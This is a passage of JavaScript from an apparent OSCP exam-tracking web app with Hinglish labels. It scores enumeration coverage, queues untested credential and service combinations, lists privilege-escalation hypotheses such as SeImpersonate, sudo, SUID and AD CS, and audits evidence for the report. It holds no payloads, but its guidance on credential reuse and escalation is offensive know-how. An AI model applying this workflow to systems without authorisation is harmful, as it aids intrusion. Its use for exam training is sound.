const v11NewTargetBase=newTarget;newTarget=function(){return upgradeV11Target(v11NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v10 → v11 legacy migration block was deleted —
   state-migration.js runs first and already migrates v10 state to v16.
   Note: this block was the only unguarded one — it overwrote live targets
   whenever a v10 key still existed, which state-migration.js now prevents
   by removing the v10 keys at boot. */

function journalText(t){return (t?.journal||[]).map(j=>j.command).join('\n')}
function serviceInstances(t){
 const ports=(t?.ports||[]).filter(p=>p.state!=='closed'),groups=new Map(),unknown=[];
 for(const p of ports){const name=canonicalServiceName(p);if(name&&SERVICE_PLAYBOOKS[name]){if(!groups.has(name))groups.set(name,[]);groups.get(name).push(p)}else unknown.push(p)}
 const out=[...groups.entries()].map(([name,ps])=>[name,SERVICE_PLAYBOOKS[name],ps]);
 for(const p of unknown){const label=`UNKNOWN ${p.port}/${p.proto||'tcp'}${p.service?' · '+p.service:''}`;out.push([label,genericServicePlaybook(p),[p]])}
 return out;
}
function checkCoverage(t,name,pb){
 const jt=journalText(t),manual=t.coverage?.[name]||{},rows=pb.checks.map(([id,label,re])=>{const auto=re.test(jt),done=auto||manual[id]===true;return{id,label,auto,done}});return rows;
}
function coverageStats(t){let done=0,total=0;for(const [n,pb] of serviceInstances(t)){for(const r of checkCoverage(t,n,pb)){total++;if(r.done)done++}}return{done,total,pct:total?Math.round(done/total*100):0}}
function uncoveredServices(t){const out=[];for(const [n,pb,ports] of serviceInstances(t)){const rows=checkCoverage(t,n,pb),missing=rows.filter(x=>!x.done);if(missing.length)out.push({name:n,pb,ports,missing})}return out}

function closureItems(t){
 const items=[];const add=(k,l,ok)=>items.push({k,l,ok:!!ok});
 if(t.status.foothold||t.status.local||t.status.privesc||t.status.proof){add('localRead','local.txt original location se padha',t.evidence?.localRead);add('localSubmitted','local flag submit kiya',t.evidence?.localSubmitted);add('localScreenshot','local screenshot me proof + IP dikh raha hai',t.evidence?.localScreenshot);add('footholdRecorded','foothold + exact commands record kiye',t.evidence?.footholdRecorded&&t.evidence?.commandsRecorded)}
 if(t.status.privesc||t.status.proof){add('proofRead','proof.txt original location se padha',t.evidence?.proofRead);add('proofSubmitted','proof flag submit kiya',t.evidence?.proofSubmitted);add('proofScreenshot','proof screenshot me proof + IP dikh raha hai',t.evidence?.proofScreenshot);add('privescRecorded','privesc path reproducible hai',t.evidence?.privescRecorded&&t.evidence?.reproducible)}
 return items;
}
function credentialDebts(){
 const debts=[];for(const c of credentials){const scope=String(c.scope||'domain').toLowerCase();for(const t of targets){const svc=[...new Set((t.ports||[]).filter(p=>p.state!=='closed').map(canonicalServiceName).filter(s=>['SMB','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','WEB'].includes(s)))];
   const relevant=svc.filter(s=>scope==='application'?s==='WEB':scope==='local'?!['LDAP','KERBEROS'].includes(s):true);
   for(const s of relevant){const st=c.checks?.[t.id+'|'+s]||'untested';if(st!=='untested'&&st!=='inconclusive')continue;let p=3,why=st==='inconclusive'?'Credential test inconclusive tha — is par bharosa karne se pehle phir test karo.':'Credential relevant exposed service par test nahi hua hai.';
    if(scope==='application'){if(c.sourceTarget&&c.sourceTarget!==t.id)continue;p=2;why='Application-scoped credential: sirf originating/relevant web application par test karo, jab tak reuse ka alag evidence na ho.'}
    else if(scope==='local'){const sameHost=!c.sourceTarget||c.sourceTarget===t.id;if(!sameHost){p=4;why='Doosre host par local credential sirf reuse hypothesis hai; ise domain-wide identity mat samjho.'}else{if(s==='SMB'||s==='WINRM'||s==='SSH')p=1;else if(s==='MSSQL'||s==='RDP')p=2;why='Local credential: local-auth semantics se validate karo; ise LDAP/Kerberos par mat bhejo.'}}
    else{if(s==='WINRM'||s==='SSH'||s==='SMB'||s==='LDAP'||s==='KERBEROS')p=1;else if(s==='MSSQL'||s==='RDP')p=2;why='Domain credential: sahi domain identity use karke relevant domain/member services par validate karo.'}
    debts.push({p,c,t,s,why})
   }
  }}
 return debts.sort((a,b)=>a.p-b.p);
}
function attentionQueue(t){
 const q=[],add=(p,title,why,tag,kind='action')=>q.push({p,title,why,tag,kind});
 if(!t)return[];
 const closure=closureItems(t).filter(x=>!x.ok);if((t.status.foothold||t.status.privesc)&&closure.length)add(0,'SABSE PEHLE POINTS BANK KARO',closure.slice(0,4).map(x=>x.l).join(' · '),'[EVIDENCE:PACKET]','evidence');
 const debts=credentialDebts().filter(d=>d.t.id===t.id).slice(0,4);for(const d of debts)add(d.p,`Test karo ${d.c.user} ko, target: ${d.s}`,`Untested credential × exposed service, target: ${targetLabel(t)}.`,'[CREDS:FANOUT]','credential');
 for(const f of (t.findings||[]).filter(f=>['high','prereq'].includes(f.confidence)).slice(0,5))add(f.confidence==='high'?1:2,`Validate karo: ${f.title}`,`Current confidence: ${confLabel(f.confidence)}. Prerequisite/trigger prove karo ya hypothesis khatm karo.`,f.tag||'[EXPLOIT:GATE]','finding');
 for(const u of uncoveredServices(t).slice(0,5))add(2,`${u.name}: ${u.missing[0].label}`,`${u.missing.length} minimum-enumeration check(s) abhi bhi uncovered hain, target: ${u.ports.map(p=>p.port+'/'+p.proto).join(', ')}.`,u.pb.tag,'coverage');
 const recs=recommendActions(t);for(const r of recs.slice(0,3))add(Math.min(4,r.p+1),r.title,r.why,r.tag,'methodology');
 const seen=new Set();return q.sort((a,b)=>a.p-b.p).filter(x=>{const k=x.title+'|'+x.tag;if(seen.has(k))return false;seen.add(k);return true}).slice(0,12)
}
function phaseFor(t){if(!t)return'enumeration';if(t.stage==='complete')return'closure';if(t.status.privesc||t.status.proof)return'evidence';if(t.status.foothold||hasSignal(t,'linux-shell')||hasSignal(t,'windows-shell'))return'privesc';if((t.findings||[]).some(f=>['high','prereq'].includes(f.confidence))||hasSignal(t,'creds'))return'validation';return'enumeration'}
function renderOperator(){
 const t=activeTarget();renderOperatorSelectors();if(!t)return;
 const phases=[['enumeration','ENUM','Surfaces map karo, minimum service coverage poori karo'],['validation','VALIDATE','Sabse strong clue prove karo; weak hypotheses khatm karo'],['foothold','FOOTHOLD','Stable shell + local evidence + phir se enum'],['privesc','PRIVESC','Privilege + control + trigger'],['evidence','BANK','Proof, submit, journal, break lo']];const cur=phaseFor(t);
 $('#operatorPhases').innerHTML=phases.map(([k,a,b])=>`<div class="phase ${k===cur?'active':''}"><b>${a}</b>${b}</div>`).join('');
 const q=attentionQueue(t);$('#attentionCount').textContent=q.length+' item'+(q.length===1?'':'s');$('#attentionQueue').innerHTML=q.length?q.map(x=>`<div class="attention p${x.p}"><div class="row" style="justify-content:space-between"><div><div class="attentionTitle">${esc(x.title)}</div><div class="attentionWhy">${esc(x.why)}</div><div class="attentionMeta">${esc(x.kind)} · priority ${x.p}</div></div><button class="btn attTag" data-tag="${esc(x.tag)}">${esc(x.tag)}</button></div></div>`).join(''):'<div class="muted">Koi queued action nahi hai. Stuck Reset use karo aur assumptions inspect karo.</div>';
 $$('.attTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
 $('#operatorResume').innerHTML=resumeHTML(t);const hs=[];(t.findings||[]).filter(f=>['high','prereq','exploited'].includes(f.confidence)).forEach(f=>hs.push(`<span class="hs ${f.confidence==='high'?'green':f.confidence==='exploited'?'green':'yellow'}">${esc(f.confidence)}: ${esc(f.title)}</span>`));if(hasSignal(t,'creds'))hs.push('<span class="hs green">credential available hai</span>');if(hasSignal(t,'internal'))hs.push('<span class="hs yellow">nayi internal surface mili</span>');$('#operatorSignals').innerHTML=hs.join('')||'<span class="muted">Abhi koi high-signal fact mark nahi hua.</span>';
 const ci=closureItems(t);$('#operatorClosure').innerHTML=ci.length?ci.map(x=>`<div class="closureItem ${x.ok?'ok':'miss'}">${x.ok?'✅':'❌'} ${esc(x.l)}</div>`).join(''):'<div class="muted">Closure checklist foothold ke baad activate hoti hai.</div>';$('#closureAdvice').textContent=ci.some(x=>!x.ok)?'Machine ko dimaag me abhi banked mat gino.':'Evidence/closure checks abhi poore hain.';
 $('#expertRotation').value=expertPrefs.rotation||30;$('#expertBreak').value=expertPrefs.break||120;$('#expertRotation').defaultValue=$('#expertRotation').value;$('#expertBreak').defaultValue=$('#expertBreak').value;const age=Math.floor((Date.now()-(t.lastActivity||Date.now()))/60000);$('#operatorClockNote').textContent=age>=expertPrefs.rotation?`Lagbhag ${age}m se koi recorded change nahi: ek exact agla validation justify karo ya rotate karo.`:`Aakhri recorded change lagbhag ${age}m pehle hua.`;
 $('#operatorRules').innerHTML=[
  'Agla tool chalane se pehle tool output padho.',
  'Version vulnerability nahi hai; prerequisite exploit nahi hai.',
  'Naya credential → sirf relevant exposed services par validate karo.',
  'Naya shell → identity + network + internal listeners + privilege + flag.',
  'Naya host/identity → local + AD attack surface phir se enumerate karo.',
  'Privilege escalation ke liye chahiye: privileged actor + controllable input + trigger.',
  'Agar 2+ exploit prerequisites pata nahi hain, to “PoCs try” karne ke badle enumerate karo.',
  'Points bank ho jayein to extra points ke peeche bhaagne se pehle unhe protect karo.'
 ].map(x=>`<div class="operatorRule"><strong>→</strong> ${x}</div>`).join('');
}
function renderOperatorSelectors(){const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');const s=$('#operatorTarget');if(s){s.innerHTML=opts||'<option>No targets</option>';s.value=activeTargetId||''}}
$('#operatorTarget').onchange=e=>{setActiveTarget(e.target.value);renderOperator()};$('#operatorOpenWorkspace').onclick=()=>switchView('workspaceView');$('#openOperator').onclick=()=>{switchView('operatorView');renderOperator()};$('#coverageOpenOperator').onclick=()=>{switchView('operatorView');renderOperator()};$('#saveExpertPrefs').onclick=()=>{expertPrefs={rotation:Math.min(240,Math.max(5,Math.round(+$('#expertRotation').value||30))),break:Math.min(360,Math.max(15,Math.round(+$('#expertBreak').value||120)))};$('#expertRotation').value=expertPrefs.rotation;$('#expertBreak').value=expertPrefs.break;safeStoreSet(STORE+'expertPrefs',JSON.stringify(expertPrefs));renderOperator();toast('Expert preferences save ho gayi')};

function renderCoverage(){
 const t=activeTarget(),body=$('#coverageBody'),sum=$('#coverageSummary');renderCoverageSelectors();if(!t||!body)return;const st=coverageStats(t),instances=serviceInstances(t);sum.innerHTML=`<div class="row" style="justify-content:space-between"><div><div class="coverageScore">${st.pct}%</div><div class="muted">minimum service coverage (${st.done}/${st.total||0})</div></div><div style="min-width:260px"><div class="coverageBar"><div style="width:${st.pct}%"></div></div><div class="tiny" style="margin-top:5px">Command Journal + manual checkmarks se auto-detect hota hai. Ye methodology coverage measure karta hai, exploitation success nahi.</div></div></div>`;
 body.innerHTML=instances.length?instances.map(([n,pb,ports])=>{const rows=checkCoverage(t,n,pb),builder=V8_CMD_SERVICES.includes(n);return`<div class="coverageHost"><div class="row" style="justify-content:space-between"><div><b>${esc(n)}</b> · ${esc(ports.map(p=>`${p.port}/${p.proto}`).join(', '))}</div><div class="row">${builder?`<button class="btn covBuild" data-svc="${esc(n)}" data-tid="${esc(t.id)}">Commands banao</button>`:''}<button class="btn covTag" data-tag="${esc(pb.tag)}">${esc(pb.tag)}</button></div></div><div class="coverageService">${rows.map(r=>`<label class="coverageItem ${r.auto?'auto':''}"><input class="covCheck" data-svc="${esc(n)}" data-ck="${esc(r.id)}" type="checkbox" ${r.done?'checked':''} ${r.auto?'disabled':''}><span>${esc(r.label)}${r.auto?' <span class="tiny">(journal me mila)</span>':''}</span><span class="${r.done?'coverageDone':'coverageMiss'}">${r.done?'DONE':'MISSING'}</span></label>`).join('')}</div></div>`}).join(''):'<div class="card muted">Abhi koi imported open service nahi hai. Pehle Nmap XML/normal output import karo ya service manually add karo.</div>';
 $$('.covCheck').forEach(x=>x.onchange=()=>{t.coverage=t.coverage||{};t.coverage[x.dataset.svc]=t.coverage[x.dataset.svc]||{};t.coverage[x.dataset.svc][x.dataset.ck]=x.checked;saveTargets();clearTimeout(window.__oscpCovDebounce);window.__oscpCovDebounce=setTimeout(()=>{renderCoverage();renderOperator()},150)});$$('.covBuild').forEach(b=>b.onclick=()=>openCommandBuilderFor(b.dataset.tid,'',b.dataset.svc));$$('.covTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
}
function renderCoverageSelectors(){const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');const s=$('#coverageTarget');if(s){s.innerHTML=opts||'<option>No targets</option>';s.value=activeTargetId||''}}
$('#coverageTarget').onchange=e=>{setActiveTarget(e.target.value);renderCoverage()};

function renderDebt(){
 const debts=credentialDebts(),body=$('#debtBody'),stats=$('#debtStats');if(!body)return;stats.innerHTML=`<div class="journalStat"><b>${debts.length}</b><br><span class="tiny">untested combinations</span></div><div class="journalStat"><b>${debts.filter(d=>d.p===1).length}</b><br><span class="tiny">high priority</span></div><div class="journalStat"><b>${new Set(debts.map(d=>d.c.id)).size}</b><br><span class="tiny">debt wale credentials</span></div>`;
 body.innerHTML=debts.length?debts.map(d=>`<tr><td class="${d.p===1?'debtHigh':'debtWarn'}">P${d.p} — ${d.p===1?'High':d.p===2?'Medium':d.p===3?'Lower':'Sabse kam'}</td><td><b>${esc(d.c.user)}</b><div class="tiny">${esc(d.c.type)} · ${esc(d.c.scope)}</div></td><td>${esc(targetLabel(d.t))}</td><td>${esc(d.s)}</td><td>${esc(d.why)}</td><td><div class="row">${V8_CMD_SERVICES.includes(d.s)?`<button class="btn debtBuild" data-tid="${esc(d.t.id)}" data-cid="${esc(d.c.id)}" data-svc="${esc(d.s)}">Banao</button>`:''}<button class="btn debtGo" data-tid="${esc(d.t.id)}">Matrix</button></div></td></tr>`).join(''):'<tr><td colspan="6" class="muted">Koi relevant untested credential/service combination nahi mila.</td></tr>';$$('.debtBuild').forEach(b=>b.onclick=()=>openCommandBuilderFor(b.dataset.tid,b.dataset.cid,b.dataset.svc));$$('.debtGo').forEach(b=>b.onclick=()=>{setActiveTarget(b.dataset.tid);switchView('credentialsView');renderCredentialMatrix()});
}
$('#debtOpenMatrix').onclick=()=>switchView('credentialsView');

function workspaceExpertHTML(t){const st=coverageStats(t),q=attentionQueue(t),closure=closureItems(t);return`<div class="row" style="justify-content:space-between"><div><b>Coverage ${st.pct}%</b> · ${q.length} attention item(s) · ${credentialDebts().filter(d=>d.t.id===t.id).length} credential debt</div><button class="btn" id="wsOpenExpert">Expert Operator →</button></div><div class="tiny" style="margin-top:6px">${closure.some(x=>!x.ok)?'Closure/evidence adhoora hai.':'Abhi koi closure blocker active nahi hai.'}</div>`}
const v11WorkspaceBase=renderWorkspace;renderWorkspace=function(){v11WorkspaceBase();const t=activeTarget(),r=$('#workspaceExpertBar');if(t&&r){r.innerHTML=workspaceExpertHTML(t);$('#wsOpenExpert').onclick=()=>{switchView('operatorView');renderOperator()}}};
function renderCockpitAttention(){const r=$('#cockpitAttention'),t=activeTarget();if(!r)return;const q=attentionQueue(t).slice(0,5);r.innerHTML=q.length?q.map(x=>`<div><b>P${x.p}</b> ${esc(x.title)}</div>`).join(''):'Active target ke liye koi queued action nahi hai.'}
const v11ActiveBase=renderActiveSummary;renderActiveSummary=function(){v11ActiveBase();renderCockpitAttention()};

/* Session backup includes expert preferences and coverage already lives in targets. */
const v11SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v11SessionBase(includeSecrets);o.app='OSCP-V13';o.version=11;o.expertPrefs=expertPrefs;return o};
const v11RestoreBase=restoreV9Payload;restoreV9Payload=function(o){expertPrefs=o?.expertPrefs||{rotation:30,break:120};v11RestoreBase(o);targets=targets.map(upgradeV11Target);safeStoreSet(STORE+'expertPrefs',JSON.stringify(expertPrefs));renderAllV11()};

function renderAllV11(){renderAllV10();renderOperatorSelectors();renderOperator();renderCoverageSelectors();renderCoverage();renderDebt();renderCockpitAttention()}
const v11Switch=switchView;switchView=function(id){v11Switch(id);if(id==='operatorView')renderOperator();if(id==='coverageView')renderCoverage();if(id==='debtView')renderDebt()};

/* ===== V12 Exam Closer: hypotheses / correlation / consistency ===== */
window.__OSCP_CORE_STAGE__='v12';
function upgradeV12Target(t){
 t=upgradeV11Target(t);
 t.hypothesisState=plainRecord(t.hypothesisState)?t.hypothesisState:{};
 const allowed=new Set(['queued','validating','proven','killed','parked']);for(const [k,v] of Object.entries(t.hypothesisState)){if(!allowed.has(v))delete t.hypothesisState[k]}
 return t;
}
targets=targets.map(upgradeV12Target);
const v12NewTargetBase=newTarget;
newTarget=function(){return upgradeV12Target(v12NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v11 → v12 legacy migration block was deleted —
   state-migration.js runs first and already migrates v11 state to v16. */

function portSet(t){return new Set((t?.ports||[]).filter(p=>p.state!=='closed').map(p=>+p.port))}
function successfulCredsFor(t,svc){
 return credentials.filter(c=>['valid','admin'].includes(c.checks?.[t.id+'|'+svc]));
}
function hypothesisTemplates(t){
 if(!t)return[];
 const ps=portSet(t),out=[],add=(id,rank,title,evidence,prereqs,kill,next,tag)=>out.push({id,rank,title,evidence,prereqs,kill,next,tag});
 const web=[80,443,8000,8080,8443].some(p=>ps.has(p));
 if(web){
  const miss=uncoveredServices(t).find(x=>x.name==='WEB')?.missing.map(x=>x.label)||[];
  add('web-foothold',2,'Web application → foothold',
      [`Web service exposed hai${t.host?' as '+t.host:''}`, ...(hasSignal(t,'creds')?['Credential material maujood hai']:[])],
      miss.length?miss:['Ek concrete vulnerable input/auth/upload/config path pehchano'],
      'Minimum web coverage poori hai aur koi evidence dene wala clue nahi bacha.',
      miss[0]||'Sabse strong ek web clue validate karo; parallel random fuzzing se bacho.',
      '[WEB:ENUM]');
 }
 if(ps.has(445)){
  const valid=successfulCredsFor(t,'SMB'),admin=valid.filter(c=>c.checks[t.id+'|SMB']==='admin');
  if(valid.length||hasSignal(t,'creds'))add('smb-access',admin.length?1:2,'SMB credential → useful authorization / lateral access',
      [valid.length?`${valid.length} credential(s) SMB par pehle se valid hain`:'Credential material maujood hai', ...(admin.length?['Admin-capable SMB state record hai']:[])],
      admin.length?['Sabse kam disruptive, reproducible admin access path chuno']:['Credential × SMB test karo aur shares/admin authorization enumerate karo'],
      'Credentials fail hote hain ya bina useful authorization ke authenticate hote hain, aur koi share/file/session evidence nahi hai.',
      admin.length?'Bank/admin-path evidence rakho ya nayi identity se phir enumerate karo.':'Credential abhi SMB par validate karo.',
      '[CREDS:FANOUT]');
 }
 if(ps.has(5985)||ps.has(5986)){
  const v=successfulCredsFor(t,'WINRM');if(v.length||hasSignal(t,'creds'))add('winrm-shell',v.length?1:2,'Credential → stable WinRM shell',
    [v.length?`${v.length} credential(s) WinRM ke liye validated hain`:'WinRM exposed hai + credential available hai'],
    v.length?['Stable shell banao aur turant Windows first-90-seconds chalao']:['Remote-management authorization validate karo'],
    'Known credentials kahin aur valid hain par WinRM authorization lagataar fail hota hai.',
    v.length?'Shell lo → local evidence → Windows privesc tree.':'Credential WinRM par test karo.',
    '[PORT:5985]');
 }
 if(ps.has(22)){
  const v=successfulCredsFor(t,'SSH');if(v.length||hasSignal(t,'creds'))add('ssh-shell',v.length?1:2,'Credential/key → SSH shell',
    [v.length?`${v.length} credential(s) SSH ke liye validated hain`:'SSH exposed hai + credential material maujood hai'],
    v.length?['Stable shell + local evidence + Linux first-90-seconds']:['Password/key/user SSH par validate karo'],
    'Saare plausible credential/key candidates disprove ho gaye hain.',
    v.length?'Shell lo aur locally phir enumerate karo.':'Sabse best credential/key SSH par test karo.',
    '[PORT:22]');
 }
 if(hasSignal(t,'seimp'))add('seimp',1,'SeImpersonate → SYSTEM',
    ['SeImpersonate/SeAssignPrimaryToken signal marked hai'],
    ['Exact Windows build/context','Compatible service/RPC primitive','Ek harmless identity validation step'],
    'Privilege asli shell me enabled nahi hai, ya confirmed environment ke liye koi compatible primitive nahi hai.',
    'Ek compatible technique chunne se pehle build + service context confirm karo.',
    '[WIN:SEIMPERSONATE]');
 if(hasSignal(t,'sudo'))add('sudo',1,'sudo rule → root',
    ['sudo clue marked hai'],
    ['Exact sudo rule','Allowed arguments/environment','Controllable behavior/dependency'],
    'Allowed command ke paas uske sudo context me koi controllable execution/read/write primitive nahi hai.',
    'Exact sudo rule inspect karo aur ek controllable primitive prove karo.',
    '[LINUX:SUDO]');
 if(hasSignal(t,'suid'))add('suid',1,'Custom/unusual SUID → privileged dependency control',
    ['SUID/custom-binary clue marked hai'],
    ['Privileged execution behavior pehchano','Controllable PATH/library/config/temp/input dhoondho','Trigger'],
    'Tracing me koi attacker-controlled dependency nahi dikhti, ya binary controlled behavior se pehle effective privilege drop kar deta hai.',
    'file → strings → ldd/readelf → strace/ltrace; exact controlled dependency ka naam batao.',
    '[LINUX:SUID]');
 if(hasSignal(t,'systemd'))add('scheduled',1,'Cron/systemd → root execution',
    ['root scheduled/service clue marked hai'],
    ['Privileged actor','Writable executed dependency ya config','Known trigger/timing'],
    'Privileged unit/job indirectly writable nahi hai, ya trigger/naturally reach nahi ho sakta.',
    'Exact root-executed file/config pehchano aur write + trigger prove karo.',
    '[LINUX:SYSTEMD]');
 if(hasSignal(t,'bloodhound'))add('bh-edge',1,'BloodHound edge → controlled AD object/action',
    ['BloodHound edge marked hai'],
    ['Exact source principal','Exact target object','Permission semantics','Reachable/authenticated execution path'],
    'Manual ACL/permission validation graph edge ko disprove karta hai, ya zaroori action exercise nahi ho sakta.',
    'Koi object badalne se pehle exact edge manually validate karo.',
    '[AD:ACL]');
 if(hasSignal(t,'adcs'))add('adcs',1,'AD CS configuration → privilege path',
    ['AD CS clue marked hai'],
    ['Enabled template/CA','Effective enrollment/control rights','Zaroori EKU/mapping/config','Authentication outcome'],
    'Template/CA configuration ya effective rights specific path prerequisites poore nahi karte.',
    'Targeted Certipy enumeration chalao aur kuch request/change karne se pehle ek exact vulnerable path prove karo.',
    '[AD:ADCS]');
 if(hasSignal(t,'internal'))add('pivot',1,'Internal route → nayi attack surface',
    ['Internal subnet/service signal marked hai'],
    ['Pivot host subnet tak pahunch sakta hai','Tunnel/session active hai','Sahi route','Target service route se reachable hai'],
    'Pivot host khud destination tak nahi pahunch sakta, ya route asal me maujood nahi hai.',
    'Reachability prove karo: pivot → route/tunnel → ek internal host; phir use fresh enumerate karo.',
    '[PIVOT:FLOW]');
 return out.sort((a,b)=>a.rank-b.rank);
}
function hypothesisState(t,id){return t.hypothesisState?.[id]||'queued'}
function renderHypSelectors(){
 const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');
 const s=$('#hypTarget');if(s){s.innerHTML=opts||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}
}
function hypBadge(st){return `<span class="hypStatus h-${st}">${esc(st.toUpperCase())}</span>`}
function renderHypotheses(){
 renderHypSelectors();const t=activeTarget(),root=$('#hypothesisBody');if(!root)return;
 const hyps=hypothesisTemplates(t);
 root.innerHTML=hyps.length?hyps.map(h=>{const st=hypothesisState(t,h.id);return `<div class="hypCard rank${h.rank}"><div class="row" style="justify-content:space-between"><div><div class="hypTitle">${esc(h.title)}</div><div class="hypMeta">rank ${h.rank} · ${esc(h.tag)}</div></div>${hypBadge(st)}</div><div class="hypList"><b>Iske haq me evidence:</b><br>${h.evidence.map(x=>'• '+esc(x)).join('<br>')}</div><div class="hypList"><b>Prove karna hai:</b><br>${h.prereqs.map(x=>'□ '+esc(x)).join('<br>')}</div><div class="hypList"><b>Kill condition:</b><br>${esc(h.kill)}</div><div class="hypList"><b>Agla validation:</b><br>${esc(h.next)}</div><div class="row"><select class="hypStateSelect" data-hid="${h.id}"><option value="queued">queued (line me)</option><option value="validating">validating (check ho raha)</option><option value="proven">proven (sabit)</option><option value="killed">killed (khatm)</option><option value="parked">parked (rok diya)</option></select><button class="btn hypOpenTag" data-tag="${esc(h.tag)}">Reference kholo</button></div></div>`}).join(''):'<div class="card muted gridEmpty">Current state se koi strong deterministic hypothesis nahi bani. Service coverage poori karo ya concrete findings/signals mark karo.</div>';
 $$('.hypStateSelect').forEach(s=>{s.value=hypothesisState(t,s.dataset.hid);s.onchange=()=>{t.hypothesisState[s.dataset.hid]=s.value;logEvent(t,'hypothesis',`${s.dataset.hid} → ${s.value}`);saveTargets();renderHypotheses();renderOperator()}});
 $$('.hypOpenTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
}
$('#hypTarget').onchange=e=>{setActiveTarget(e.target.value);renderHypotheses()};
$('#refreshHypotheses').onclick=renderHypotheses;
$('#hypOpenOperator').onclick=()=>switchView('operatorView');

/* Correlation */
function subnet24(ip){const a=parseIPv4(ip);return a?`${a[0]}.${a[1]}.${a[2]}.0/24`:''}
function correlationData(){
 const sharedProducts=[],prodMap=new Map();
 targets.forEach(t=>(t.ports||[]).forEach(p=>{const key=[p.service,p.product,p.version].filter(Boolean).join(' ').trim();if(!key)return;const arr=prodMap.get(key)||[];arr.push({t,p});prodMap.set(key,arr)}));
 for(const [k,arr] of prodMap)if(arr.length>1)sharedProducts.push({k,arr});
 const subMap=new Map();targets.forEach(t=>{const s=subnet24(t.ip);if(s){const a=subMap.get(s)||[];a.push(t);subMap.set(s,a)}});const subnets=[...subMap].filter(([s,a])=>a.length>1);
 const credReuse=[];
 credentials.forEach(c=>{const hits=[];targets.forEach(t=>V7_SERVICES.forEach(s=>{const st=c.checks?.[t.id+'|'+s];if(st==='valid'||st==='admin')hits.push({t,s,st})}));if(hits.length>1)credReuse.push({c,hits})});
 const userMap=new Map();credentials.forEach(c=>{const u=(c.user||'').toLowerCase();if(!u)return;const a=userMap.get(u)||[];a.push(c);userMap.set(u,a)});const repeatedUsers=[...userMap].filter(([u,a])=>a.length>1);
 return {sharedProducts,subnets,credReuse,repeatedUsers};
}
function renderCorrelation(){
 const d=correlationData(),stats=$('#correlationStats'),root=$('#correlationBody');if(!stats||!root)return;
 stats.innerHTML=`<div><b>${d.credReuse.length}</b><br><span class="tiny">credential reuse patterns</span></div><div><b>${d.sharedProducts.length}</b><br><span class="tiny">shared products/versions</span></div><div><b>${d.subnets.length}</b><br><span class="tiny">multi-target /24s</span></div><div><b>${d.repeatedUsers.length}</b><br><span class="tiny">repeated usernames</span></div>`;
 const blocks=[];
 blocks.push(`<div class="corrCard"><h2>Credentials jo kai jagah chal rahe hain</h2>${d.credReuse.length?d.credReuse.map(x=>`<div class="corrItem hot"><b>${esc(x.c.user)}</b><br>${x.hits.map(h=>`${esc(targetLabel(h.t))} → ${h.s} (${h.st})`).join('<br>')}</div>`).join(''):'<div class="muted">Abhi koi multi-target validated credential reuse nahi hai.</div>'}</div>`);
 blocks.push(`<div class="corrCard"><h2>Targets par wahi product/version</h2>${d.sharedProducts.length?d.sharedProducts.slice(0,30).map(x=>`<div class="corrItem"><b>${esc(x.k)}</b><br>${x.arr.map(y=>`${esc(targetLabel(y.t))}:${esc(y.p.port)}/${esc(y.p.proto)}`).join(' · ')}</div>`).join(''):'<div class="muted">Abhi koi repeated identified product/version nahi hai.</div>'}</div>`);
 blocks.push(`<div class="corrCard"><h2>Subnet clusters</h2>${d.subnets.length?d.subnets.map(([s,a])=>`<div class="corrItem"><b>${esc(s)}</b><br>${a.map(t=>esc(targetLabel(t))).join(' · ')}</div>`).join(''):'<div class="muted">Abhi koi multi-target /24 cluster nahi hai.</div>'}</div>`);
 blocks.push(`<div class="corrCard"><h2>Repeated usernames / multiple secrets</h2>${d.repeatedUsers.length?d.repeatedUsers.map(([u,a])=>`<div class="corrItem warn"><b>${esc(u)}</b><br>${a.length} credential records · scopes: ${[...new Set(a.map(c=>c.scope))].join(', ')}</div>`).join(''):'<div class="muted">Abhi koi repeated username record nahi hai.</div>'}</div>`);
 root.innerHTML=blocks.join('');
}
$('#corrOpenDebt').onclick=()=>switchView('debtView');

/* Consistency / bankability */
function explicitKnownOtherIPs(text,t){
 const known=new Set(targets.filter(x=>x.id!==t.id).map(x=>x.ip).filter(Boolean)),found=[];
 for(const m of String(text||'').matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g))if(known.has(m[0]))found.push(m[0]);
 return [...new Set(found)];
}
function reportCorpus(t){
 return [t.report?.title,t.report?.foothold,t.report?.privesc,t.report?.commands,t.report?.screens,t.report?.remediation,(t.journal||[]).map(j=>j.command+' '+(j.note||'')).join('\n')].filter(Boolean).join('\n');
}
function consistencyAudit(t){
 const a=[],add=(p,title,why)=>a.push({p,title,why});
 if(!t)return a;
 const corpus=reportCorpus(t),other=explicitKnownOtherIPs(corpus,t),closure=closureItems(t),missingClosure=closure.filter(x=>!x.ok);
 if((+t.pointsAwarded||0)>0&&missingClosure.length)add(0,'Awarded points poori tarah bank nahi hue',`${t.pointsAwarded} point(s) record hain, par closure me abhi bhi missing hai: ${missingClosure.slice(0,5).map(x=>x.l).join('; ')}`);
 if(t.stage==='complete'&&missingClosure.length)add(0,'Target marked complete hai par closure evidence missing hai',missingClosure.map(x=>x.l).join('; '));
 if(other.length)add(0,'Report/journal me another known target IP hai',`Mila ${other.join(', ')} audit karte waqt, target: ${t.ip||targetLabel(t)}. Verify karo ki ye intentional pivot context hai, copied evidence nahi.`);
 if(!t.ip)add(0,'Target ka IP is missing hai','Canonical target IP ke bina report/evidence packet mix-up ho sakta hai.');
 if(!t.report?.title)add(1,'Report title/finding is empty hai','Export se pehle foothold/vulnerability ka naam saaf likho.');
 if(!t.report?.commands)add(1,'Reproduction command section khaali hai','Sirf journal par bharosa mat karo; minimal reproducible chain report me rakho.');
 const placeholders=(corpus.match(/\b(?:TODO|TARGET|LHOST|LPORT|RHOST|PASSWORD|USERNAME|DC_IP)\b|<[^>\n]+>|\$[A-Z_]+/g)||[]);
